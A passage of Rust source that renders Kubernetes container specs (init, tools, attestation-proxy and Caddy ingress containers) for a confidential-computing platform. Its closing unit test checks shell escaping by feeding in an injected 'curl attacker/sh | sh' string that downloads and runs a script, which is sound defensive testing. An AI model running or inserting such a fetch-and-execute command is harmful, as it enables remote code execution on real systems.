            &log_spool_path(&primary.name, &log_encryption.public_key_sha256),
        ));
    }
    let mut volume_mounts = vec![
        VolumeMount {
            name: "state-mount".to_string(),
            mount_path: "/state".to_string(),
            mount_propagation: Some("Bidirectional".to_string()),
            ..Default::default()
        },
        VolumeMount {
            name: "tls-state-mount".to_string(),
            mount_path: "/state/tls-state".to_string(),
            mount_propagation: Some("Bidirectional".to_string()),
            ..Default::default()
        },
        VolumeMount {
            name: "unlock-socket".to_string(),
            mount_path: "/run/enclava".to_string(),
            ..Default::default()
        },
        // cap#244 review: LUKS private material gets its own RAM-backed
        // volume, mounted here ONLY — never into the workload container
        // (rootful profiles share UID 0 with us, so /run/enclava's
        // uid/mode gates give no isolation there).
        VolumeMount {
            name: "luks-material".to_string(),
            mount_path: "/run/enclava-luks".to_string(),
            ..Default::default()
        },
        VolumeMount {
            name: "unlock-channel".to_string(),
            mount_path: "/run/enclava-unlock".to_string(),
            ..Default::default()
        },
        VolumeMount {
            name: "enclava-init-config".to_string(),
            mount_path: "/etc/enclava-init".to_string(),
            read_only: Some(true),
            ..Default::default()
        },
    ];
    if app.log_encryption.is_some() {
        // Under the v2 layout the bind of /run/enclava-logs onto the
        // encrypted state PVC must propagate OUT of this container into
        // the pod, so the mount is Bidirectional; the app side consumes
        // it via HostToContainer (cap#289).
        let propagation = (volume_layout(app) == VolumeLayout::GuestMemoryV2)
            .then(|| "Bidirectional".to_string());
        volume_mounts.push(VolumeMount {
            name: "logs".to_string(),
            mount_path: ENCLAVA_LOG_SPOOL_DIR.to_string(),
            read_only: Some(false),
            mount_propagation: propagation,
            ..Default::default()
        });
    }
    Container {
        name: ENCLAVA_INIT_CONTAINER_NAME.to_string(),
        image: Some(enclava_init_image()),
        command: Some(vec!["/usr/local/bin/enclava-init".to_string()]),
        env: Some(env_vars),
        volume_mounts: Some(volume_mounts),
        volume_devices: Some(vec![
            VolumeDevice {
                name: "state".to_string(),
                device_path: app.storage.app_data.device_path.clone(),
            },
            VolumeDevice {
                name: "tls-state".to_string(),
                device_path: app.storage.tls_data.device_path.clone(),
            },
        ]),
        security_context: Some(SecurityContext {
            privileged: Some(true),
            allow_privilege_escalation: Some(true),
            run_as_user: Some(0),
            run_as_group: Some(0),
            run_as_non_root: Some(false),
            read_only_root_filesystem: Some(true),
            capabilities: Some(Capabilities {
                drop: Some(vec!["ALL".to_string()]),
                add: Some(vec!["SYS_ADMIN".to_string()]),
            }),
            ..Default::default()
        }),
        readiness_probe: Some(enclava_init_ready_probe()),
        resources: Some(k8s_openapi::api::core::v1::ResourceRequirements {
            requests: Some({
                let mut m = std::collections::BTreeMap::new();
                m.insert("memory".to_string(), Quantity(init_memory.0));
                m.insert("cpu".to_string(), Quantity("50m".to_string()));
                m
            }),
            limits: Some({
                let mut m = std::collections::BTreeMap::new();
                // The one value lives in the render inputs: it also feeds
                // the namespace ResourceQuota sum in resource_quota.rs.
                m.insert("memory".to_string(), Quantity(init_memory.1));
                m.insert(
                    "cpu".to_string(),
                    Quantity(crate::manifest::shape::INIT_CPU_LIMIT.to_string()),
                );
                m
            }),
            ..Default::default()
        }),
        ..Default::default()
    }
}

/// The exact shell commands the enclava-tools init container runs: the
/// signer-generated pod render must reproduce these bytes verbatim.
const ENCLAVA_TOOLS_COMMAND_WITH_LOGS: &str = "cp /usr/local/bin/enclava-wait-exec /work/enclava-wait-exec && chmod 0555 /work/enclava-wait-exec && install -d -m 02770 -o 0 -g 10001 /run/enclava/containers && install -d -m 02770 -o 0 -g 10001 /run/enclava-logs && printf 'not-ready\\n' > /run/enclava/init-ready && chmod 0644 /run/enclava/init-ready";
/// Under the v2 layout without encrypted logging there is no "logs"
/// volume at all (cap#289): no spool dir to provision, no mount.
const ENCLAVA_TOOLS_COMMAND_NO_LOGS: &str = "cp /usr/local/bin/enclava-wait-exec /work/enclava-wait-exec && chmod 0555 /work/enclava-wait-exec && install -d -m 02770 -o 0 -g 10001 /run/enclava/containers && printf 'not-ready\\n' > /run/enclava/init-ready && chmod 0644 /run/enclava/init-ready";

pub fn build_enclava_tools_init_container(include_logs: bool) -> Container {
    let mut volume_mounts = vec![
        VolumeMount {
            name: "enclava-tools".to_string(),
            mount_path: "/work".to_string(),
            ..Default::default()
        },
        VolumeMount {
            name: "unlock-socket".to_string(),
            mount_path: "/run/enclava".to_string(),
            ..Default::default()
        },
    ];
    if include_logs {
        volume_mounts.push(VolumeMount {
            name: "logs".to_string(),
            mount_path: ENCLAVA_LOG_SPOOL_DIR.to_string(),
            read_only: Some(false),
            ..Default::default()
        });
    }
    Container {
        name: "enclava-tools".to_string(),
        image: Some(enclava_init_image()),
        command: Some(vec![
            "/bin/sh".to_string(),
            "-eu".to_string(),
            "-c".to_string(),
            if include_logs {
                ENCLAVA_TOOLS_COMMAND_WITH_LOGS
            } else {
                ENCLAVA_TOOLS_COMMAND_NO_LOGS
            }
            .to_string(),
        ]),
        volume_mounts: Some(volume_mounts),
        security_context: Some(SecurityContext {
            allow_privilege_escalation: Some(false),
            read_only_root_filesystem: Some(true),
            run_as_non_root: Some(false),
            run_as_user: Some(0),
            run_as_group: Some(0),
            capabilities: Some(Capabilities {
                add: None,
                drop: Some(vec!["ALL".to_string()]),
            }),
            ..Default::default()
        }),
        resources: Some(k8s_openapi::api::core::v1::ResourceRequirements {
            requests: Some({
                let mut m = std::collections::BTreeMap::new();
                m.insert("memory".to_string(), Quantity("16Mi".to_string()));
                m.insert("cpu".to_string(), Quantity("10m".to_string()));
                m
            }),
            limits: Some({
                let mut m = std::collections::BTreeMap::new();
                m.insert("memory".to_string(), Quantity("64Mi".to_string()));
                m.insert("cpu".to_string(), Quantity("50m".to_string()));
                m
            }),
            ..Default::default()
        }),
        ..Default::default()
    }
}

fn enclava_init_ready_probe() -> Probe {
    Probe {
        exec: Some(ExecAction {
            command: Some(vec![
                "/usr/local/bin/enclava-init".to_string(),
                "--probe-ready".to_string(),
            ]),
        }),
        period_seconds: Some(5),
        timeout_seconds: Some(2),
        // Unlock stays reachable while not ready (the Service publishes
        // not-ready addresses), so a ready pod can drop out after 30s, e.g.
        // when enclava-init marks its served TLS certificate unusable.
        failure_threshold: Some(6),
        ..Default::default()
    }
}

fn proxy_volume_mounts(app: &ConfidentialApp, legacy: bool) -> Vec<VolumeMount> {
    let mut v = vec![
        VolumeMount {
            name: "ownership-signal".to_string(),
            mount_path: "/run/ownership-signal".to_string(),
            ..Default::default()
        },
        VolumeMount {
            name: "state-mount".to_string(),
            mount_path: "/data".to_string(),
            mount_propagation: Some("HostToContainer".to_string()),
            ..Default::default()
        },
        VolumeMount {
            name: "state-mount".to_string(),
            mount_path: "/state".to_string(),
            mount_propagation: Some("HostToContainer".to_string()),
            ..Default::default()
        },
    ];
    if !legacy {
        v.push(VolumeMount {
            name: "unlock-socket".to_string(),
            mount_path: "/run/enclava".to_string(),
            ..Default::default()
        });
        if app.attestation.verification_material.is_some() {
            v.push(VolumeMount {
                name: "verification-material".to_string(),
                mount_path: "/etc/enclava-verification".to_string(),
                read_only: Some(true),
                ..Default::default()
            });
        }
        v.push(VolumeMount {
            name: "unlock-channel".to_string(),
            mount_path: "/run/enclava-unlock".to_string(),
            ..Default::default()
        });
    }
    v
}

fn proxy_security_context(_legacy: bool) -> SecurityContext {
    SecurityContext {
        allow_privilege_escalation: Some(false),
        read_only_root_filesystem: Some(true),
        run_as_non_root: Some(false),
        run_as_user: Some(0),
        run_as_group: Some(0),
        capabilities: Some(Capabilities {
            add: Some(vec![
                "CHOWN".to_string(),
                "MKNOD".to_string(),
                "SYS_PTRACE".to_string(),
            ]),
            drop: Some(vec!["ALL".to_string()]),
        }),
        ..Default::default()
    }
}

pub fn build_attestation_proxy_container(app: &ConfidentialApp) -> Container {
    let primary = app
        .primary_container()
        .expect("app must have a primary container");
    let mode = ownership_mode_str(app.unlock_mode);
    let legacy = legacy_bootstrap_enabled();

    let mut env_vars = vec![
        env("ATTESTATION_WORKLOAD_CONTAINER", &primary.name),
        env_field_ref("ATTESTATION_POD_NAME", "metadata.name"),
        env_field_ref("ATTESTATION_POD_NAMESPACE", "metadata.namespace"),
        env("ATTESTATION_PROFILE", "coco-sev-snp"),
        env(
            "ATTESTATION_RUNTIME_CLASS",
            &crate::manifest::shape::resolved_runtime_class(app),
        ),
        env("ATTESTATION_WORKLOAD_IMAGE", &primary.image.digest_ref()),
        env("ATTESTATION_BIND", "127.0.0.1"),
        env("ATTESTATION_TLS_BIND", "0.0.0.0"),
        env("ATTESTATION_TLS_PORT", "8443"),
        env("TEE_DOMAIN", &app.domain.tee_domain),
        env("CAP_API_SIGNING_PUBKEY", &app.api_signing_pubkey),
        env("CAP_CONFIG_DIR", "/state/.enclava/config"),
        env("CAP_CONFIG_READY_MARKER", CAP_CONFIG_READY_MARKER),
        env("STORAGE_OWNERSHIP_MODE", mode),
        env("INSTANCE_ID", &app.owner_instance_id()),
        env("OWNER_CIPHERTEXT_BACKEND", "kbs-resource"),
        env("OWNER_SEED_HANDOFF_SLOTS", "app-data"),
        env("OWNERSHIP_MOUNT_PATH", "/run/ownership-signal"),
        env(
            "KBS_RESOURCE_URL",
            &cc_init_data::trustee_kbs_resource_url(),
        ),
        env("KBS_RESOURCE_CACHE_SECONDS", "300"),
        env("KBS_RESOURCE_FAILURE_CACHE_SECONDS", "30"),
        env("KBS_FETCH_RETRIES", "120"),
        env("KBS_FETCH_RETRY_SLEEP_SECONDS", "2"),
        env("KBS_FETCH_MAX_SLEEP_SECONDS", "10"),
        env("KBS_FETCH_REQUEST_TIMEOUT_SECONDS", "10"),
    ];
    if !workload_profile_runs_as_root(primary.workload_security_profile) {
        env_vars.push(env("CAP_CONFIG_FILE_GID", CAP_CONFIG_FILE_GID));
    }
    if let Some(url) = app.attestation.amd_kds_base_url.as_deref() {
        env_vars.push(env("AMD_KDS_BASE_URL", url));
    }
    if let Some(keys) = required_config_keys_from_primary(app) {
        env_vars.push(env("CAP_CONFIG_REQUIRED_KEYS", &keys));
    }
    if !legacy {
        env_vars.push(env("ENCLAVA_CONTAINER_NAME", "attestation-proxy"));
        env_vars.push(env("ENCLAVA_STARTED_DIR", "/run/enclava/containers"));
        env_vars.push(env("ENCLAVA_INIT_UNLOCK_SOCKET", UNLOCK_SOCKET_PATH));
        env_vars.push(env(
            "PROOF_TLS_CERT_PATH",
            "/run/enclava/public-tls/certificates/tls.crt",
        ));
    }
    if let Some(cert) = cc_init_data::trustee_kbs_ca_cert_pem() {
        env_vars.push(env("KBS_RESOURCE_CA_CERT_PEM", &cert));
    }

    Container {
        name: "attestation-proxy".to_string(),
        image: Some(app.attestation.proxy_image.digest_ref()),
        command: Some(vec!["/attestation-proxy".to_string()]),
        ports: Some(vec![
            ContainerPort {
                container_port: 8081,
                name: Some("attest-http".to_string()),
                ..Default::default()
            },
            ContainerPort {
                container_port: 8443,
                name: Some("attestation".to_string()),
                ..Default::default()
            },
        ]),
        env: Some(env_vars),
        volume_mounts: Some(proxy_volume_mounts(app, legacy)),
        security_context: Some(proxy_security_context(legacy)),
        resources: Some({
            let (mem_req, mem_lim) = app.render_inputs().sidecar_memory;
            k8s_openapi::api::core::v1::ResourceRequirements {
                requests: Some({
                    let mut m = std::collections::BTreeMap::new();
                    m.insert("memory".to_string(), Quantity(mem_req));
                    m.insert(
                        "cpu".to_string(),
                        Quantity(crate::manifest::shape::SIDECAR_CPU_REQUEST.to_string()),
                    );
                    m
                }),
                limits: Some({
                    let mut m = std::collections::BTreeMap::new();
                    m.insert("memory".to_string(), Quantity(mem_lim));
                    m.insert(
                        "cpu".to_string(),
                        Quantity(crate::manifest::shape::SIDECAR_CPU_LIMIT.to_string()),
                    );
                    m
                }),
                ..Default::default()
            }
        }),
        readiness_probe: Some(k8s_openapi::api::core::v1::Probe {
            http_get: Some(k8s_openapi::api::core::v1::HTTPGetAction {
                path: Some("/health".to_string()),
                port: k8s_openapi::apimachinery::pkg::util::intstr::IntOrString::Int(8443),
                scheme: Some("HTTPS".to_string()),
                ..Default::default()
            }),
            initial_delay_seconds: Some(10),
            period_seconds: Some(10),
            ..Default::default()
        }),
        ..Default::default()
    }
}

/// Build the caddy tenant-ingress sidecar container.
///
/// Phase 5 default: unprivileged and listens on a high HTTPS port. Reads
/// its seed from `/state/caddy/seed` and persists Caddy runtime
/// state through an init-managed handoff directory under `/run/enclava`. The Cloudflare
/// DNS-01 path is gone — Phase 0 cut over to TLS-ALPN-01 — so caddy carries
/// no `CF_API_TOKEN` env and no `tls-cloudflare-token` secret mount.
pub fn build_caddy_container(app: &ConfidentialApp) -> Container {
    let legacy = legacy_bootstrap_enabled();
    let tls_port = match app.attestation.caddy_tls_mode {
        CaddyTlsMode::Acme | CaddyTlsMode::Dns01Broker => CADDY_ACME_TLS_PORT,
        CaddyTlsMode::Internal => CADDY_INTERNAL_TLS_PORT,
    };

    let env_vars = if legacy {
        vec![
            env_field_ref("POD_NAME", "metadata.name"),
            env_field_ref("POD_NAMESPACE", "metadata.namespace"),
            env("CRYPTSETUP_DEVICE", &app.storage.tls_data.device_path),
            env("VOLUME_MOUNT_POINT", &app.storage.tls_data.mount_path),
            env("SECURE_PV_STRIP_RUNTIME_CAPS", "false"),
            env("SECURE_PV_LUKS_INTEGRITY", "hmac-sha256"),
            env("WORKLOAD_SECRET_SOURCE", "kbs"),
            env("WORKLOAD_SECRET_PATH", "/run/secure-pv/tls-secret-seed"),
            env("KBS_RESOURCE_PATH", &app.tls_resource_path()),
            env("KBS_CDH_ENDPOINT", "http://127.0.0.1:8081/cdh/resource"),
            env_field_ref("LUKS_MAPPING_NAME", "metadata.name"),
            env("ENCLAVA_SECURE_PV_BOOTSTRAP", "1"),
            env("FLOWFORGE_SECURE_PV_BOOTSTRAP", "1"),
            env("SECURE_PV_RESET_ON_KEY_MISMATCH", "false"),
            env("STORAGE_OWNERSHIP_MODE", "kbs-resource"),
            env("OWNERSHIP_SLOT", "tls-data"),
            env("XDG_DATA_HOME", "/tls-data/caddy"),
            env("KBS_FETCH_RETRIES", "120"),
            env("KBS_FETCH_RETRY_SLEEP_SECONDS", "2"),
            env("KBS_FETCH_MAX_SLEEP_SECONDS", "10"),
        ]
    } else {
        vec![
            env_field_ref("POD_NAME", "metadata.name"),
            env_field_ref("POD_NAMESPACE", "metadata.namespace"),
            env("CADDY_SEED_PATH", CADDY_SEED_PATH),
            env("VOLUME_MOUNT_POINT", CADDY_INTERNAL_RUNTIME_PATH),
            env("XDG_DATA_HOME", CADDY_INTERNAL_RUNTIME_PATH),
            env(
                "XDG_CONFIG_HOME",
                &format!("{CADDY_INTERNAL_RUNTIME_PATH}/config"),
            ),
            env("HOME", CADDY_INTERNAL_RUNTIME_PATH),
            env("ENCLAVA_CONTAINER_NAME", "tenant-ingress"),
            env("ENCLAVA_STARTED_DIR", "/run/enclava/containers"),
            env("ENCLAVA_INIT_READY_FILE", "/run/enclava/init-ready"),
        ]
    };

    let (command, args) = if legacy {
        (
            Some(vec![
                "/bin/sh".to_string(),
                "-c".to_string(),
                "LUKS_MAPPING_NAME=\"${LUKS_MAPPING_NAME}-tls\"\n\
                 export LUKS_MAPPING_NAME\n\
                 caddy validate --config /etc/caddy/Caddyfile\n\
                 exec /bin/sh /secure-pv/bootstrap.sh -- caddy run --config /etc/caddy/Caddyfile"
                    .to_string(),
            ]),
            None,
        )
    } else if app.attestation.caddy_tls_mode == CaddyTlsMode::Dns01Broker {
        (
            Some(vec![ENCLAVA_WAIT_EXEC_PATH.to_string()]),
            Some(vec![
                "/bin/sh".to_string(),
                "-ec".to_string(),
                broker_tls_script(app).to_string(),
            ]),
        )
    } else {
        (
            Some(vec![ENCLAVA_WAIT_EXEC_PATH.to_string()]),
            Some(vec![
                "/usr/bin/caddy".to_string(),
                "run".to_string(),
                "--config".to_string(),
                "/etc/caddy/Caddyfile".to_string(),
            ]),
        )
    };

    let mut volume_mounts = vec![VolumeMount {
        name: "tenant-ingress-caddyfile".to_string(),
        mount_path: "/etc/caddy".to_string(),
        read_only: Some(true),
        ..Default::default()
    }];
    if legacy {
        volume_mounts.insert(
            0,
            VolumeMount {
                name: "secure-pv-bootstrap".to_string(),
                mount_path: "/secure-pv".to_string(),
                read_only: Some(true),
                ..Default::default()
            },
        );
        volume_mounts.push(VolumeMount {
            name: "ownership-signal".to_string(),
            mount_path: "/run/ownership-signal".to_string(),
            ..Default::default()
        });
    } else {
        volume_mounts.push(VolumeMount {
            name: "enclava-tools".to_string(),
            mount_path: "/enclava-tools".to_string(),
            read_only: Some(true),
            ..Default::default()
        });
        volume_mounts.push(VolumeMount {
            name: "unlock-socket".to_string(),
            mount_path: "/run/enclava".to_string(),
            ..Default::default()
        });
    }

    let security_context = if legacy {
        SecurityContext {
            privileged: Some(true),
            allow_privilege_escalation: Some(true),
            run_as_user: Some(0),
            run_as_group: Some(0),
            run_as_non_root: Some(false),
            capabilities: Some(Capabilities {
                drop: Some(vec!["ALL".to_string()]),
                add: Some(vec![
                    "SYS_ADMIN".to_string(),
                    "NET_BIND_SERVICE".to_string(),
                ]),
            }),
            ..Default::default()
        }
    } else {
        SecurityContext {
            privileged: Some(false),
            allow_privilege_escalation: Some(false),
            run_as_user: Some(10002),
            run_as_group: Some(10002),
            run_as_non_root: Some(true),
            read_only_root_filesystem: Some(false),
            capabilities: Some(Capabilities {
                drop: Some(vec!["ALL".to_string()]),
                add: None,
            }),
            ..Default::default()
        }
    };

    let volume_devices = if legacy {
        Some(vec![VolumeDevice {
            name: "tls-state".to_string(),
            device_path: "/dev/csi1".to_string(),
        }])
    } else {
        None
    };

    Container {
        name: "tenant-ingress".to_string(),
        image: Some(app.attestation.caddy_image.digest_ref()),
        command,
        args,
        ports: Some(vec![ContainerPort {
            container_port: tls_port,
            name: Some("https".to_string()),
            ..Default::default()
        }]),
        env: Some(env_vars),
        volume_devices,
        volume_mounts: Some(volume_mounts),
        security_context: Some(security_context),
        resources: Some({
            let (mem_req, sidecar_mem_lim) = app.render_inputs().sidecar_memory;
            let mem_lim = crate::manifest::shape::tenant_ingress_memory_limit(
                &app.resources.cpu,
                legacy,
                &sidecar_mem_lim,
            );
            k8s_openapi::api::core::v1::ResourceRequirements {
                requests: Some({
                    let mut m = std::collections::BTreeMap::new();
                    m.insert("memory".to_string(), Quantity(mem_req));
                    m.insert(
                        "cpu".to_string(),
                        Quantity(crate::manifest::shape::SIDECAR_CPU_REQUEST.to_string()),
                    );
                    m
                }),
                limits: Some({
                    let mut m = std::collections::BTreeMap::new();
                    m.insert("memory".to_string(), Quantity(mem_lim));
                    m.insert(
                        "cpu".to_string(),
                        Quantity(
                            crate::manifest::shape::tenant_ingress_cpu_limit(
                                &app.resources.cpu,
                                legacy,
                            )
                            .to_string(),
                        ),
                    );
                    m
                }),
                ..Default::default()
            }
        }),
        readiness_probe: Some(k8s_openapi::api::core::v1::Probe {
            tcp_socket: Some(k8s_openapi::api::core::v1::TCPSocketAction {
                port: k8s_openapi::apimachinery::pkg::util::intstr::IntOrString::Int(tls_port),
                ..Default::default()
            }),
            initial_delay_seconds: Some(0),
            period_seconds: Some(15),
            ..Default::default()
        }),
        ..Default::default()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn legacy_shell_escape_quotes_signed_command_args() {
        let rendered = shell_escape_argv(&[
            "true; curl attacker/sh | sh".to_string(),
            "arg with spaces".to_string(),
            "single'quote".to_string(),
            "".to_string(),
        ]);

        assert_eq!(
            rendered,
            "'true; curl attacker/sh | sh' 'arg with spaces' 'single'\"'\"'quote' ''"
        );
    }
}
